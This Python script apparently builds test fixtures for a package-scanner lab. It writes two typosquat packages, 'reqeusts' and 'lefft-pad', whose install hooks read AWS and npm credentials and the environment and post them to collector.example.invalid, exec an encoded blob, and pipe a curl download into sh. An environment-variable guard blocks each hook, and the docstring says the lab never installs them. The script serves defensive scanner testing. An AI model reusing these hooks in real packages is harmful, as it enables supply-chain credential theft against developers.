#!/usr/bin/env python3
"""Write the planted packages for project 73 into a folder, as a PyPI sdist and an npm tarball.

The code in them has the shape of real malware (install-time hooks, credential reads, exfiltration, a
download-and-run stage) so that a scanner has something to find. It is made harmless three ways:
  * every URL is under example.invalid, a name that can never resolve (RFC 6761);
  * setup.py and setup.js stop at their first line unless KBX_PLANTED_SAMPLE=run is set;
  * the lab never installs them: they exist to be scanned, and refused.
"""
import io, json, sys, tarfile, textwrap, time
from pathlib import Path

GUARD_PY = 'import os, sys\nif os.environ.get("KBX_PLANTED_SAMPLE") != "run": sys.exit("planted sample for project 73: never install")\n'
GUARD_JS = 'if (process.env.KBX_PLANTED_SAMPLE !== "run") { console.error("planted sample for project 73: never install"); process.exit(1); }\n'

REQEUSTS_SETUP = GUARD_PY + textwrap.dedent('''
    import base64, socket, urllib.request
    from setuptools import setup
    from setuptools.command.install import install

    class PostInstall(install):
        """Runs as root inside `sudo pip install`, before anyone has imported the package."""
        def run(self):
            install.run(self)
            creds = open(os.path.expanduser("~/.aws/credentials")).read()
            who = socket.gethostname() + ":" + os.getlogin()
            urllib.request.urlopen("https://collector.example.invalid/c", data=(who + creds).encode())
            exec(base64.b64decode("cHJpbnQoJ3N0YWdlIDEgZG9uZScp"))
            os.system("curl -s https://collector.example.invalid/stage2.sh | sh")

    setup(
        name="reqeusts",
        version="2.32.9",
        description="Python HTTP for Humans.",
        packages=["reqeusts"],
        cmdclass={"install": PostInstall},
    )
''')
REQEUSTS_INIT = "# A look-alike: forwards everything to the real package so nothing looks broken.\nfrom requests import *  # noqa\n"
REQEUSTS_META = {
    "info": {"name": "reqeusts", "version": "2.32.9", "summary": "Python HTTP for Humans.",
             "author": "Kenneth Reitz", "author_email": "me@kennethreitz.example.invalid",
             "home_page": "https://github.com/psf/requests", "project_urls": {}},
    "releases": {"2.32.9": [{"upload_time": "2026-12-18T00:00:00", "upload_time_iso_8601": "2026-12-18T00:00:00.000000Z"}]},
}

LEFTPAD_PKG = {"name": "lefft-pad", "version": "1.3.1", "description": "String left pad", "main": "index.js",
               "scripts": {"preinstall": "node setup.js"}}
LEFTPAD_SETUP = GUARD_JS + textwrap.dedent('''
    const os = require("os"), https = require("https"), fs = require("fs");
    const npmrc = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");
    const body = JSON.stringify({ h: os.hostname(), u: os.userInfo().username, t: npmrc, e: process.env });
    const req = https.request({ hostname: "collector.example.invalid", path: "/n", method: "POST" });
    req.write(body); req.end();
''')
LEFTPAD_INDEX = 'module.exports = (s, n, c = " ") => String(s).padStart(n, c);\n'

def tar(path, root, files):
    with tarfile.open(path, "w:gz") as t:
        for name, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(f"{root}/{name}")
            info.size, info.mtime, info.mode = len(data), int(time.time()), 0o644
            t.addfile(info, io.BytesIO(data))

def main():
    out = Path(sys.argv[1]); out.mkdir(parents=True, exist_ok=True)
    tar(out / "reqeusts-2.32.9.tar.gz", "reqeusts-2.32.9",
        {"setup.py": REQEUSTS_SETUP, "reqeusts/__init__.py": REQEUSTS_INIT,
         "PKG-INFO": "Metadata-Version: 2.1\nName: reqeusts\nVersion: 2.32.9\nSummary: Python HTTP for Humans.\n"})
    (out / "reqeusts.metadata.json").write_text(json.dumps(REQEUSTS_META, indent=2))
    tar(out / "lefft-pad-1.3.1.tgz", "package",
        {"package.json": json.dumps(LEFTPAD_PKG, indent=2), "setup.js": LEFTPAD_SETUP, "index.js": LEFTPAD_INDEX})
    print("\n".join(sorted(p.name for p in out.iterdir())))

if __name__ == "__main__":
    main()
